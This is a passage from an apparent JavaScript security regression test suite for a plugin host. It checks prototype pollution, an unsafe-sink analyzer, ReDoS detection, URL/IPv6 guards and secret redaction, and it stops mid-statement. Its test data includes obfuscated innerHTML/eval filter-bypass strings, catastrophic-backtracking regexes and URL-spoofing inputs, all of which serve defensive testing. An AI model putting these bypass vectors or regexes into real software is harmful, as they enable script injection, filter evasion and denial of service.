    const stPolluted = await mgr.getPluginSelfUpdateStatus('demo-proto-polluted', { currentVersion: '1.0.0' });
    assert.equal(stPolluted.ok, true);
    assert.equal(stPolluted.source, null);
    const chkPolluted = await mgr.checkPluginSelfUpdate('demo-proto-polluted', { currentVersion: '1.0.0' });
    assert.equal(chkPolluted.source, null);
    const applyPolluted = await mgr.applyPluginUpdate('demo-proto-polluted');
    assert.equal(applyPolluted.ok, false);
    assert.equal(applyPolluted.reason, 'ERR_UPDATE_SOURCE_UNBOUND');
    const stCtor = await mgr.getPluginSelfUpdateStatus('constructor', { currentVersion: '1.0.0' });
    assert.equal(stCtor.ok, false);
    assert.equal(stCtor.reason, 'ERR_INVALID_PLUGIN_ID');
  } finally {
    delete Object.prototype['demo-proto-polluted'];
    rmSafe(tmpDir);
  }

  // 5. trust-policy-port.js optional return keys are accurately documented
  const trustPortSrc = fs.readFileSync(path.join(__dirname, '..', '..', 'src', 'core', 'trust-policy-port.js'), 'utf8');
  assert.match(trustPortSrc, /pinned\?:\s*boolean/);
  assert.match(trustPortSrc, /actualSha256\?:\s*string\s*\|\s*null/);

  // 6. js-sink-analyzer detects .source (literal/var/new RegExp/member), JSON.stringify (primitives/arrays/objects), encodeURIComponent, encodeURI, escape in both modes
  const bypassVectors = [
    'el[/innerHTML/.source] = x;',
    'const r = /innerHTML/; el[r.source] = x;',
    'el[new RegExp("innerHTML").source] = x;',
    'const o = { r: /innerHTML/ }; el[o.r.source] = x;',
    'el[JSON.stringify("innerHTML").slice(1, -1)] = x;',
    'el[JSON.stringify(["innerHTML", 1]).slice(2, 11)] = x;',
    'el[JSON.stringify({ a: "innerHTML" }).slice(6, 15)] = x;',
    'el[encodeURIComponent("innerHTML")] = x;',
    'globalThis[encodeURI("eval")]("1");',
    'globalThis[escape("eval")]("1");',
    'el[escape("inner HTML").replace("%20", "")] = x;',
    'el[escape("inner한HTML").replace("%uD55C", "")] = x;',
    'el[/innerHTML/.toString().slice(1, -1)] = x;',
    'el[String(/innerHTML/).slice(1, -1)] = x;',
    'const rx2 = /innerHTML/i; el[rx2.toString().slice(1, -2)] = x;',
    'el[String(new RegExp("innerHTML")).slice(1, -1)] = x;',
    'el[("" + /innerHTML/).slice(1, -1)] = x;',
    'el[(/innerHTML/ + "").slice(1, -1)] = x;',
    'const rx3 = /innerHTML/; el[("" + rx3).slice(1, -1)] = x;',
  ];
  for (const code of bypassVectors) {
    const acornRes = scanUnsafeSinksAst(code);
    assert.equal(acornRes.ok, false, `Acorn must block: ${code}`);
  }
  const benignSinkExpr =
    'const s = /safe_pat/.source + /safe_pat/.toString() + String(/safe_pat/) + new RegExp("").toString() + encodeURIComponent("hello") + encodeURIComponent("\\uD800") + JSON.stringify([unknownVar]) + JSON.stringify({ a: unknownVar });';
  assert.equal(scanUnsafeSinksAst(benignSinkExpr).ok, true);

  // 7. ReDoS exponential-branching & ES2024 /v unicodeSets string disjunctions rejected in < 50ms
  assert.equal(isLinearTimeSafeRegex('^abc$', ''), true, 'Positive control: simple linear regex must be allowed');
  assert.equal(isLinearTimeSafeRegex('[a-z]+', 'i'), true, 'Positive control: simple char class repeat must be allowed');
  const evilRegex1 = 'a?'.repeat(28) + 'a{28}b';
  const evilRegex2 = '(|a)'.repeat(15) + 'b';
  const evilRegexV1 = '^[\\q{a|aa|aaa}]+$';
  const evilRegexV2 = '^[\\q{a|aa}]+$';
  assert.equal(isLinearTimeSafeRegex(evilRegex1, ''), false);
  assert.equal(isLinearTimeSafeRegex(evilRegex2, ''), false);
  assert.equal(isLinearTimeSafeRegex(evilRegexV1, 'v'), false);
  assert.equal(isLinearTimeSafeRegex(evilRegexV2, 'v'), false);
  const redosCode = [
    `const s1 = "${'a'.repeat(28)}".replace(/${evilRegex1}/, "y");`,
    `const s2 = "${'a'.repeat(28)}c".replace(/${evilRegex2}/, "w");`,
    `const s3 = "${'a'.repeat(40)}b".replace(/${evilRegexV1}/v, "");`,
    `const s4 = "${'a'.repeat(40)}b".replace(/${evilRegexV2}/v, "");`,
  ].join('\n');
  const redosRes = scanUnsafeSinksAst(redosCode);
  assert.equal(redosRes.ok, true);
  assert.deepEqual(redosRes.violations, []);

  // 8. Standalone bundled Acorn 8.19 parser validates strict ECMAScript arrow params, yield/await scoping, and rest constraints
  const bundledAcorn = require('../../packages/sdk/dist/acorn.cjs');
  const invalidArrows = [
    '((a)) => a;',
    '((a) = 1) => a;',
    'function* g() { (a = yield 1) => a; }',
    'async function f() { (a = await 1) => a; }',
    'async (a = await 1) => a;',
    'async (a = await) => a;',
    'async (await) => a;',
    'async (a = obj[await 1]) => a;',
    'const f = async (a = async (b = await 1) => b) => a;',
    'async (x = (y = await) => y) => x;',
    'async (x = (await) => 1) => x;',
    'function* g() { return (x = (y = yield) => y) => x; }',
    'function* g() { return (x = (yield) => 1) => x; }',
    '([obj.x] = [1]) => 1;',
    '({ a: obj.x } = {}) => 1;',
    '([...obj.x] = []) => 1;',
    'const f = (...a,) => a;',
    'const f = (...a = 1) => a;',
    'const f = ([...a,]) => a;',
    'const f = ({...a,}) => a;',
    'const f = ([...a = 1]) => a;',
    'const f = ({...a = 1}) => a;',
    'const f = ([...a, b]) => a;',
    'const f = ({...a, b}) => a;',
    '[...a,] = x;',
    '({...a,} = x);',
  ];
  for (const badArrow of invalidArrows) {
    assert.throws(() => bundledAcorn.parse(badArrow, { ecmaVersion: 'latest', sourceType: 'script' }), SyntaxError);
    assert.equal(scanUnsafeSinksAst(badArrow).ok, false, `SDK scanner must reject invalid syntax: ${badArrow}`);
  }
  const validArrows = [
    'const f = (a = (1), b = function() { return 2; }, c = obj.prop) => a;',
    'const f = async (a = async () => await 1) => a;',
    'const f = async (a = () => { let await = 1; return await; }) => a;',
    'const f = async (a = () => await) => a;',
    'const f = async (a = (b = async () => await 1) => b) => a;',
    'function* g() { return (x = () => yield) => x; }',
    '({ a } = {}) => a;',
    '([a] = [1]) => a;',
    '([...a] = []) => a;',
    '({...a} = {}) => a;',
    'const x = [...a,];',
    'const y = {...a,};',
  ];
  for (const goodCode of validArrows) {
    assert.equal(bundledAcorn.parse(goodCode, { ecmaVersion: 'latest', sourceType: 'script' }).type, 'Program');
    assert.equal(scanUnsafeSinksAst(goodCode).ok, true, `SDK scanner must accept valid JS: ${goodCode}`);
  }
}));

// ============================================================================
// TC-V410-A04: Kernel configBridge & context-v3 secrets/updates direct diagnostics & deep-freeze
// ============================================================================
test('TC-V410-A04: kernel configBridge and context-v3 deep-freeze direct diagnostics and synthesize on null bridge replies', veridgerCase('ANTIGRAVITY_NATIVE_ADDON_HOST-TC-SEC-0122', async () => {
  const { createRendererKernel } = require('../../src/runtime/renderer/kernel');

  let replyMode = 'direct';
  const mockHostBridge = {
    docGenId: 1,
    profileId: 'test-desktop',
    setPortalClaim: () => ({ ok: true }),
    saveSettings: async () =>
      replyMode === 'direct'
        ? { ok: false, reason: 'ERR_SETTINGS_WRITE_FAILED', diagnostic: normalizeHostDiagnostic({ code: 'ERR_SETTINGS_WRITE_FAILED' }) }
        : null,
    reportError: () => {},
    ping: () => ({ ok: true }),
    readConfigScope: async () =>
      replyMode === 'direct'
        ? { ok: false, status: 'error', reason: 'ERR_CONFIG_READ_FAILED', diagnostic: normalizeHostDiagnostic({ code: 'ERR_CONFIG_READ_FAILED' }) }
        : null,
    writeConfigScope: async () =>
      replyMode === 'direct'
        ? { ok: false, reason: 'ERR_CONFIG_CAS_CONFLICT', diagnostic: normalizeHostDiagnostic({ code: 'ERR_CONFIG_CAS_CONFLICT' }) }
        : null,
    refreshConfigScope: async () =>
      replyMode === 'direct'
        ? {
            ok: false,
            scopeId: 's1',
            hostRefreshed: false,
            hostRefreshReason: 'ERR_HOST_REFRESH_TIMEOUT',
            reason: 'ERR_HOST_REFRESH_TIMEOUT',
            diagnostic: normalizeHostDiagnostic({ code: 'ERR_HOST_REFRESH_TIMEOUT' }),
            hostRefreshDiagnostic: normalizeHostDiagnostic({ code: 'ERR_HOST_REFRESH_TIMEOUT' }),
          }
        : null,
    invokeConfigAction: async () =>
      replyMode === 'direct'
        ? { ok: false, reason: 'ERR_HOST_ACTION_FAILED', diagnostic: normalizeHostDiagnostic({ code: 'ERR_HOST_ACTION_FAILED' }) }
        : null,
    listConfigBackups: async () =>
      replyMode === 'direct'
        ? { ok: false, reason: 'ERR_CONFIG_BACKUP_LIST_FAILED', diagnostic: normalizeHostDiagnostic({ code: 'ERR_CONFIG_BACKUP_LIST_FAILED' }) }
        : null,
    restoreConfigBackup: async () =>
      replyMode === 'direct'
        ? { ok: false, reason: 'ERR_CONFIG_BACKUP_RESTORE_FAILED', diagnostic: normalizeHostDiagnostic({ code: 'ERR_CONFIG_BACKUP_RESTORE_FAILED' }) }
        : null,
    secretsSet: async () =>
      replyMode === 'direct'
        ? {
            ok: false,
            reason: 'ERR_SECRET_TOO_LARGE',
            diagnostic: { code: 'ERR_SECRET_TOO_LARGE', category: 'validation', httpStatus: null, retryable: false, safeSummary: 'too big' },
          }
        : null,
    secretsHas: async () => null,
    secretsDelete: async () => ({ ok: false, reason: 'ERR_SECRETS_DELETE_FAILED' }),
    secretsList: async () => ({ ok: true, keys: ['a', 'b'] }),
    getPluginUpdateStatus: async () => ({
      ok: true,
      supported: true,
      pluginId: 'diag-kernel-test',
      nested: { tags: [{ name: 'v1.1.0' }], diagnostic: { code: 'ERR_NET_TIMEOUT' } },
    }),
    checkPluginUpdate: async () => ({
      ok: false,
      supported: true,
      pluginId: 'diag-kernel-test',
      reason: 'ERR_GITHUB_TIMEOUT',
      diagnostic: { code: 'ERR_GITHUB_TIMEOUT' },
    }),
    requestPluginUpdate: async () => ({
      ok: false,
      supported: true,
      applied: false,
      pluginId: 'diag-kernel-test',
      reason: 'ERR_PLUGIN_UPDATE_FAILED',
      diagnostic: normalizeHostDiagnostic({ code: 'ERR_PLUGIN_UPDATE_FAILED' }),
    }),
  };

  const doc = {
    documentElement: { setAttribute() {}, removeAttribute() {}, appendChild() {}, querySelectorAll: () => [] },
    head: { appendChild() {}, querySelectorAll: () => [] },
    body: { appendChild() {}, querySelectorAll: () => [] },
    createElement: () => ({ setAttribute() {}, style: {}, appendChild() {}, remove() {}, addEventListener() {}, removeEventListener() {} }),
    addEventListener() {},
    removeEventListener() {},
    querySelector: () => null,
    querySelectorAll: () => [],
  };
  const win = {
    document: doc,
    addEventListener() {},
    removeEventListener() {},
    matchMedia: () => ({ matches: false, addEventListener() {}, removeEventListener() {} }),
    navigator: { language: 'en-US', userActivation: { isActive: true } },
  };
  const hostToken = 'tok-v410-a04-0123456789abcdef';
  const kernel = createRendererKernel(doc, win);
  kernel.boot({ hostBridge: mockHostBridge, docGenId: 1, hostToken, surface: 'desktop' });
  const capturedCtx = kernel.createPluginHandle(
    {
      pluginId: 'diag-kernel-test',
      version: '1.0.0',
      apiVersion: 3,
      trustLevel: 'trusted',
      hasSettingsBridge: true,
      hasConfigBridge: true,
      configScopes: [{ scopeId: 's1', access: 'rw', maxBytes: 4096, actions: ['refresh-server'] }],
      permissions: { secrets: { maxKeys: 8, maxBytes: 4096 } },
    },
    hostToken
  );
  assert.ok(capturedCtx);

  // 1. Kernel configBridge & settingsBridge direct diagnostic deep-freeze & null-reply fail-closed
  for (const mode of ['direct', 'null']) {
    replyMode = mode;
    const s = await capturedCtx.settingsBridge.save({ a: 1 });
    assert.equal(s.ok, false);
    assert.equal(Object.isFrozen(s.diagnostic), true);
    const r = await capturedCtx.configBridge.read('s1');
    assert.equal(r.ok, false);
    assert.equal(Object.isFrozen(r.diagnostic), true);
    const w = await capturedCtx.configBridge.write('s1', { a: 1 });
    assert.equal(w.ok, false);
    assert.equal(Object.isFrozen(w.diagnostic), true);
    const ref = await capturedCtx.configBridge.refresh('s1');
    assert.equal(ref.ok, false);
    assert.equal(Object.isFrozen(ref.diagnostic), true);
    assert.equal(Object.isFrozen(ref.hostRefreshDiagnostic), true);
    const act = await capturedCtx.configBridge.invokeAction('s1', 'refresh-server', { serverName: 'srv' });
    assert.equal(act.ok, false);
    assert.equal(Object.isFrozen(act.diagnostic), true);
    const bkp = await capturedCtx.configBridge.listBackups('s1');
    assert.equal(bkp.ok, false);
    assert.equal(Object.isFrozen(bkp.diagnostic), true);
    const rst = await capturedCtx.configBridge.restoreBackup('s1', { backupFileName: 'b.json' });
    assert.equal(rst.ok, false);
    assert.equal(Object.isFrozen(rst.diagnostic), true);
  }
  const dlgUnavail = capturedCtx.ui.openHostBridgeDialog();
  assert.equal(dlgUnavail.ok, false);
  assert.equal(Object.isFrozen(dlgUnavail.diagnostic), true);
  kernel.setHostBridgeDialogOpener(() => false, hostToken);
  const dlgFalse = capturedCtx.ui.openHostBridgeDialog();
  assert.equal(dlgFalse.ok, false);
  assert.equal(dlgFalse.reason, 'ERR_HOST_BRIDGE_DIALOG_UNAVAILABLE');
  assert.equal(Object.isFrozen(dlgFalse.diagnostic), true);
  kernel.setHostBridgeDialogOpener(() => {
    throw new Error('dialog_open_failed');
  }, hostToken);
  const dlgThrow = capturedCtx.ui.openHostBridgeDialog();
  assert.equal(dlgThrow.ok, false);
  assert.equal(dlgThrow.reason, 'ERR_HOST_BRIDGE_DIALOG_FAILED');
  assert.equal(Object.isFrozen(dlgThrow.diagnostic), true);

  // 2. context-v3 deep-freezes nested arrays/objects & diagnostic in secrets and updates responses
  replyMode = 'direct';
  const secFail = await capturedCtx.secrets.set('k1', 'v1');
  assert.equal(secFail.ok, false);
  assert.equal(Object.isFrozen(secFail.diagnostic), true);
  replyMode = 'null';
  const secSetNull = await capturedCtx.secrets.set('k1', 'v1');
  assert.equal(secSetNull.ok, false);
  assert.equal(Object.isFrozen(secSetNull.diagnostic), true);
  const secHasNull = await capturedCtx.secrets.has('k1');
  assert.equal(secHasNull, false);
  const secDel = await capturedCtx.secrets.delete('k1');
  assert.equal(secDel, false);
  const updOk = await capturedCtx.updates.getStatus();
  assert.equal(updOk.ok, true);
  assert.equal(Object.isFrozen(updOk.nested), true);
  assert.equal(Object.isFrozen(updOk.nested.tags), true);
  assert.equal(Object.isFrozen(updOk.nested.tags[0]), true);
  assert.equal(Object.isFrozen(updOk.nested.diagnostic), true);
  const updChk = await capturedCtx.updates.check();
  assert.equal(updChk.ok, false);
  assert.equal(Object.isFrozen(updChk.diagnostic), true);
  const updReq = await capturedCtx.updates.requestUpdate();
  assert.equal(updReq.ok, false);
  assert.equal(Object.isFrozen(updReq.diagnostic), true);

  kernel.disposePlugin('diag-kernel-test', hostToken);
}));

// ============================================================================
// TC-V410-H02: Diagnostics, Remote Bridge, URL/IP, Redactor & Runtime Build Hardening Regressions
// ============================================================================
test('TC-V410-H02: covers staged runtime require checks, DOMException/Boolean safety, Remote rawText stripping, URL/IPv6/secret guards, Zero-Raw-Echo, and O(N) PEM redaction', veridgerCase('ANTIGRAVITY_NATIVE_ADDON_HOST-TC-SEC-0123', async () => {
  const http = require('node:http');
  const { verifyZeroDepTree } = require('../../scripts/build-runtime');
  const { isOriginAllowed } = require('../../src/adapters/remote-web/origin-guard');
  const { createRemoteBridgeServer } = require('../../src/runtime/main/remote-bridge-server');
  const { checkHostUpdate, applyHostUpdate } = require('../../src/runtime/main/host-self-updater');
  const { loadVerifiedMainHookModule } = require('../../src/runtime/main/trust-verifier');
  const { saveTrustedSourcesPolicyAtomic } = require('../../src/runtime/main/trusted-asset-verifier');
  const { createAddonContextV3 } = require('../../src/runtime/renderer/context-v3');
  const { createRendererKernel } = require('../../src/runtime/renderer/kernel');

  // 1. Staged dist/runtime/ renderer-injector recordRendererError + build-runtime relative require existence check
  const stagedInjectorMod = require('../../dist/runtime/src/runtime/main/renderer-injector');
  const stagedInj = stagedInjectorMod.createRendererInjector({
    originResolver: { isSessionAllowed: () => false, isAllowedUrl: () => false, getState: () => null },
    planProvider: () => ({ active: [] }),
    policyProvider: () => ({ approved: {} }),
  });
  stagedInj.recordRendererError('p1', 'Bearer secret_1234567890');
  const stagedErrs = stagedInj.collectRendererErrors();
  assert.equal(stagedErrs.length, 1);
  assert.ok(stagedErrs[0].detail.includes('[REDACTED]'));
  assert.ok(!stagedErrs[0].detail.includes('secret_1234567890'));

  const brokenTree = makeTempDir('extenra-v410-relreq-');
  try {
    fs.mkdirSync(path.join(brokenTree, 'main'), { recursive: true });
    fs.mkdirSync(path.join(brokenTree, 'renderer'), { recursive: true });
    fs.writeFileSync(path.join(brokenTree, 'main', 'broken.js'), "require('../renderer/does-not-exist');\n", 'utf8');
    fs.writeFileSync(
      path.join(brokenTree, 'renderer', 'kernel-bundle.cjs'),
      "const __mods = { './a.js': function(m,e,require){ require('./missing-mod'); } };\n",
      'utf8'
    );
    const treeCheck = verifyZeroDepTree(brokenTree);
    assert.equal(treeCheck.ok, false);
    assert.ok(treeCheck.errors.some((e) => e.violations.includes('MISSING_RELATIVE_REQUIRE:../renderer/does-not-exist')));
    assert.ok(treeCheck.errors.some((e) => e.violations.includes('MISSING_BUNDLE_REQUIRE:./missing-mod')));
  } finally {
    rmSafe(brokenTree);
  }

  // 2. DOMException classification (same-realm + cross-realm) + Object.prototype & globalThis.Boolean immunity
  const abortDiag = sanitizeError(new DOMException('aborted', 'AbortError'));
  assert.equal(abortDiag.code, 'ERR_NET_ABORTED');
  assert.equal(abortDiag.reason, 'ERR_NET_ABORTED');
  assert.equal(abortDiag.category, 'timeout');
  assert.equal(abortDiag.retryable, true);

  const timeoutDiag = sanitizeError(new DOMException('timed out', 'TimeoutError'));
  assert.equal(timeoutDiag.code, 'ERR_NET_TIMEOUT');
  assert.equal(timeoutDiag.reason, 'ERR_NET_TIMEOUT');
  assert.equal(timeoutDiag.category, 'timeout');
  assert.equal(timeoutDiag.retryable, true);

  const signalAbortDiag = sanitizeError(AbortSignal.abort().reason);
  assert.equal(signalAbortDiag.code, 'ERR_NET_ABORTED');
  assert.equal(signalAbortDiag.category, 'timeout');
  assert.equal(signalAbortDiag.retryable, true);

  const domErrMsgDiag = normalizeHostDiagnostic(new DOMException('ERR_NET_TIMEOUT', 'Error'));
  assert.equal(domErrMsgDiag.code, 'ERR_NET_TIMEOUT');

  // Forged [Symbol.toStringTag]='DOMException' with custom getter must NOT invoke getter or spoof AbortError
  let forgedGetterCalled = false;
  const FakeDomProto = {};
  Object.defineProperty(FakeDomProto, Symbol.toStringTag, { value: 'DOMException' });
  Object.defineProperty(FakeDomProto, 'name', {
    get() {
      forgedGetterCalled = true;
      return 'AbortError';
    },
  });
  const forgedDomEx = Object.create(FakeDomProto);
  assert.equal(sanitizeError(forgedDomEx).code, 'ERR_UNKNOWN');
  assert.equal(forgedGetterCalled, false, 'forged DOMException prototype getter must never be invoked');

  const origBool = globalThis.Boolean;
  Object.defineProperty(Object.prototype, 'name', { configurable: true, writable: true, value: 'AbortError' });
  Object.defineProperty(Object.prototype, 'message', { configurable: true, writable: true, value: 'ERR_NET_TIMEOUT' });
  globalThis.Boolean = () => false;
  try {
    assert.equal(normalizeHostDiagnostic({}).code, 'ERR_UNKNOWN', 'Object.prototype.name/message pollution must be ignored');
    assert.equal(normalizeHostDiagnostic('ERR_NET_TIMEOUT').retryable, true, 'globalThis.Boolean tampering must not flip retryable');
  } finally {
    delete Object.prototype.name;
    delete Object.prototype.message;
    globalThis.Boolean = origBool;
  }

  // 3. URL scheme/slash spoofing & IANA reserved 0000::/8 IPv6
  for (const badSlashUrl of [
    'https:///@example.com/a',
    'https://///@example.com/a',
    'https:///user:pass@example.com/a',
    'https:///example.com/a',
    'https://',
    'https:example.com/admin;bypass=1/a://b',
    'https:/example.com/admin;bypass=1/a://b',
    'https:@example.com/a://b',
  ]) {
    assert.equal(validateRawUrlSyntax(badSlashUrl).ok, false, `Must reject malformed slash URL: ${badSlashUrl}`);
    assert.equal(
      evaluateNetRequest(badSlashUrl, {}, { httpsHosts: ['example.com'] }).ok,
      false,
      `evaluateNetRequest must reject: ${badSlashUrl}`
    );
  }
  assert.equal(
    isOriginAllowed('https:///@antigravity.google.com', { allowedOrigins: ['https://antigravity.google.com'] }).ok,
    false
  );
  assert.equal(isPrivateOrReservedIp('0000:0001::1'), true, 'IANA reserved 0000::/8 must be blocked');
  assert.equal(isPrivateOrReservedIp('00ff::1'), true, 'IANA reserved 0000::/8 upper bound must be blocked');
  assert.equal(isPrivateOrReservedIp('2606:4700:4700::1111'), false, 'Public IPv6 must remain allowed');

  // 4. secrets-policy sentinel-prefix bypass & depth > 32 fail-closed
  assert.equal(
    findPlaintextSecretInObject({ note: 'Bearer [REDACTED] Bearer super_secret_token_99999999' }).found,
    true,
    'Sentinel prefix before real Bearer secret must be detected'
  );
  assert.equal(
    findPlaintextSecretInObject({ note: 'Bearer [REDACTED]my-real-secret-token-12345' }).found,
    true,
    'Adjacent [REDACTED]-prefixed Bearer secret must be detected'
  );
  assert.equal(
    findPlaintextSecretInObject({ note: 'Basic [REDACTED]dXNlcjpwYXNz' }).found,
    true,
    'Adjacent [REDACTED]-prefixed Basic secret must be detected'
  );
  assert.equal(
    redactSensitiveText('Bearer [REDACTED]my-real-secret-token-12345'),
    'Bearer [REDACTED]',
    'Adjacent [REDACTED]-prefixed Bearer secret must be redacted'
  );
  assert.equal(
    redactSensitiveText('token=[REDACTED]my-real-secret-token-12345'),
    'token=[REDACTED]',
    'Adjacent [REDACTED]-prefixed unquoted KV secret must be redacted'
  );
  assert.equal(redactSensitiveText('Bearer [REDACTED], retry'), 'Bearer [REDACTED], retry');
  assert.equal(redactSensitiveText('token=[REDACTED]'), 'token=[REDACTED]');
  assert.equal(
    findPlaintextSecretInObject({ url: 'https://api.example.com?token=REDACTED&api_key=real_secret_value_12345' }).found,
    true,
    'Sentinel query param before real api_key must be detected'
  );
  assert.equal(
    findPlaintextSecretInObject({ url: 'https://api.example.com?token=REDACTED%26api_key=real_secret_value_12345' }).found,
    true,
    'Encoded sentinel query param before real api_key must be detected'
  );
  assert.equal(
    findPlaintextSecretInObject({ note: 'Bearer [REDACTED] Bearer REDACTED' }).found,
    false,
    'Multiple sentinel-only values must remain allowed'
  );
  let deepObj = { apiKey: 'sk-proj-real1234567890abcdef123456' };
  for (let i = 0; i < 35; i += 1) {
    deepObj = { nested: deepObj };
  }
  const deepCheck = findPlaintextSecretInObject(deepObj);
  assert.equal(deepCheck.found, true, 'Depth > maxDepth must fail-closed');
  assert.equal(deepCheck.reason, 'ERR_SETTINGS_PLAINTEXT_SECRET_FORBIDDEN');

  // 5. O(N) linear PEM redaction on 64KB unclosed repeated '-----BEGIN '
  const unclosedPems = '-----BEGIN '.repeat(5957);
  const pemOut = redactSensitiveText(unclosedPems);
  assert.equal(pemOut.length, Math.min(unclosedPems.length, 65536));

  // 6. Remote Host Bridge rawText stripping across /v1/config/read (plugin-files), /v1/config/write (CAS conflict), /v1/config/restore (CAS conflict)
  //    AND Zero-Raw-Echo on start() port conflict (EADDRINUSE)
  const rbTmp = makeTempDir('extenra-v410-rbridge-');
  const pluginFilesDir = path.join(rbTmp, 'plugins');
  const mcpDir = path.join(pluginFilesDir, 'plug-a');
  fs.mkdirSync(mcpDir, { recursive: true });
  const corruptMcpPath = path.join(rbTmp, 'mcp.json');
  const corruptPluginMcpPath = path.join(mcpDir, 'mcp_config.json');
  const backupDir = path.join(rbTmp, 'backups');
  fs.mkdirSync(backupDir, { recursive: true });
  fs.writeFileSync(path.join(backupDir, 'mcp.json.2026-12-08T00-00-00-000Z.12345678.bak'), '{"ok":true}\n', 'utf8');
  fs.writeFileSync(corruptMcpPath, '{"secret":"Bearer sk-proj-LEAK_VIA_CAS_CONFLICT"', 'utf8');
  fs.writeFileSync(corruptPluginMcpPath, '{"secret":"Bearer sk-proj-LEAK_VIA_PLUGIN_FILES"', 'utf8');

  const plugDir = path.join(rbTmp, 'addon-plug');
  const plugBundleRoot = path.join(plugDir, 'src');
  fs.mkdirSync(plugBundleRoot, { recursive: true });
  const plugRenderer = path.join(plugBundleRoot, 'index.js');
  fs.writeFileSync(plugRenderer, 'module.exports = function() {};\n', 'utf8');
  const plugBundleSpec = { rootDir: 'src', entryFile: 'index.js', format: 'cjs' };
  const plugBundleSha = snapshotRendererBundleInMemory(plugDir, plugBundleSpec).bundleSha256;

  const cfgBridge = createConfigBridge({
    configScopes: {
      'test:file-scope': {
        kind: 'file',
        path: corruptMcpPath,
        backupDir,
        access: 'rw',
        maxBytes: 65536,
        allowRawRecovery: true,
      },
      'test:plugin-files': {
        kind: 'plugin-files',
        rootDir: pluginFilesDir,
        fileName: 'mcp_config.json',
        access: 'ro',
        maxBytes: 65536,
        allowRawRecovery: true,
      },
    },
  });

  const manifest = {
    schemaVersion: 4,
    apiVersion: 3,
    pluginId: 'cfg-test-addon',
    displayName: 'Cfg Test',
    version: '1.0.0',
    trustLevel: 'trusted',
    capabilities: ['renderer'],
    entry: { rendererBundle: plugBundleSpec },
    configBridge: {
      scopes: [
        { scopeId: 'test:file-scope', access: 'rw', maxBytes: 65536 },
        { scopeId: 'test:plugin-files', access: 'ro', maxBytes: 65536 },
      ],
    },
    permissions: {
      configBridge: {
        scopes: [
          { scopeId: 'test:file-scope', access: 'rw', maxBytes: 65536 },
          { scopeId: 'test:plugin-files', access: 'ro', maxBytes: 65536 },
        ],
      },
    },
  };
  const bridgeSrv = createRemoteBridgeServer({
    configPath: path.join(rbTmp, 'remote-bridge.json'),
    allowedOrigins: ['https://remote.example'],
    configBridge: cfgBridge,
    planCurrentAddons: () => ({
      active: [{ pluginId: 'cfg-test-addon', manifest, resolvedEntries: { pluginRootDir: plugDir, rendererBundleRoot: plugBundleRoot } }],
      disabled: [],
      rejected: [],
    }),
    readCurrentPolicy: () => ({
      schemaVersion: 2,
      approved: {
        'cfg-test-addon': { pluginId: 'cfg-test-addon', version: '1.0.0', rendererMode: 'bundle', rendererBundleSha256: plugBundleSha, mainHookBundleSha256: null },
      },
    }),
  });

  const postBridge = (port, token, route, bodyObj) =>
    new Promise((resolve, reject) => {
      const payload = JSON.stringify(bodyObj);
      const req = http.request(
        {
          hostname: '127.0.0.1',
          port,
          path: route,
          method: 'POST',
          headers: {
            'Content-Type': 'application/json',
            'Content-Length': Buffer.byteLength(payload),
            Origin: 'https://remote.example',
            Authorization: `Bearer ${token}`,
          },
        },
        (res) => {
          let raw = '';
          res.on('data', (c) => {
            raw += c;
          });
          res.on('end', () => resolve(JSON.parse(raw)));
        }
      );
      req.on('error', reject);
      req.end(payload);
    });

  let conflictSrv = null;
  try {
    const startRes = await bridgeSrv.configure({ enabled: true, bindHost: '127.0.0.1', port: 0 });
    assert.equal(startRes.ok, true);
    const boundPort = startRes.status.listeningPort;
    const bridgeTok = startRes.status.token;

    const readPluginFiles = await postBridge(boundPort, bridgeTok, '/v1/config/read', {
      pluginId: 'cfg-test-addon',
      scopeId: 'test:plugin-files',
    });
    assert.equal(readPluginFiles.rawText, null);
    assert.equal(Array.isArray(readPluginFiles.items), true);
    assert.equal(readPluginFiles.items.length, 1);
    assert.equal(readPluginFiles.items[0].status, 'error');
    assert.equal(readPluginFiles.items[0].rawText, null, 'plugin-files corrupt item rawText must be stripped');
    assert.equal(readPluginFiles.items[0].reason, 'ERR_CONFIG_CORRUPT_DESKTOP_RECOVERY_REQUIRED');
    assert.equal(readPluginFiles.items[0].diagnostic.code, 'ERR_CONFIG_CORRUPT_DESKTOP_RECOVERY_REQUIRED');
    assert.equal(JSON.stringify(readPluginFiles).includes('sk-proj-LEAK_VIA_'), false);

    const writeCasRes = await postBridge(boundPort, bridgeTok, '/v1/config/write', {
      pluginId: 'cfg-test-addon',
      scopeId: 'test:file-scope',
      rawJson: '{}',
      expectedSha256: 'wrong-sha',
    });
    assert.equal(writeCasRes.ok, false);
    assert.equal(writeCasRes.reason, 'ERR_CONFIG_CAS_CONFLICT');
    assert.equal(writeCasRes.snapshot.rawText, null, '/v1/config/write CAS conflict must strip corrupt snapshot.rawText');
    assert.equal(writeCasRes.snapshot.reason, 'ERR_CONFIG_CORRUPT_DESKTOP_RECOVERY_REQUIRED');
    assert.equal(JSON.stringify(writeCasRes).includes('sk-proj-LEAK_VIA_'), false);

    const restoreCasRes = await postBridge(boundPort, bridgeTok, '/v1/config/restore', {
      pluginId: 'cfg-test-addon',
      scopeId: 'test:file-scope',
      backupFileName: 'mcp.json.2026-12-08T00-00-00-000Z.12345678.bak',
      expectedSha256: 'wrong-sha',
    });
    assert.equal(restoreCasRes.ok, false);
    assert.equal(restoreCasRes.reason, 'ERR_CONFIG_CAS_CONFLICT');
    assert.equal(restoreCasRes.snapshot.rawText, null, '/v1/config/restore CAS conflict must strip corrupt snapshot.rawText');
    assert.equal(restoreCasRes.snapshot.reason, 'ERR_CONFIG_CORRUPT_DESKTOP_RECOVERY_REQUIRED');
    assert.equal(JSON.stringify(restoreCasRes).includes('sk-proj-LEAK_VIA_'), false);

    // EADDRINUSE Zero-Raw-Echo on remote-bridge-server start()
    conflictSrv = createRemoteBridgeServer({
      configPath: path.join(rbTmp, 'remote-bridge-clash.json'),
      allowedOrigins: ['https://remote.example'],
    });
    const clashRes = await conflictSrv.configure({ enabled: true, bindHost: '127.0.0.1', port: boundPort });
    assert.equal(clashRes.ok, false);
    assert.equal(clashRes.reason, 'ERR_REMOTE_BRIDGE_LISTEN_FAILED');
    assert.equal(clashRes.diagnostic.code, 'ERR_REMOTE_BRIDGE_LISTEN_FAILED');
    assert.equal(clashRes.status.error, 'ERR_REMOTE_BRIDGE_LISTEN_FAILED', 'status.error must not echo raw EADDRINUSE message');
  } finally {
    if (conflictSrv) await conflictSrv.stop();
    await bridgeSrv.stop();
    rmSafe(rbTmp);
  }

  // 7. Remaining Zero-Raw-Echo sites: host-self-updater, trust-verifier, trusted-asset-verifier
  const badPolicyCheck = await checkHostUpdate({
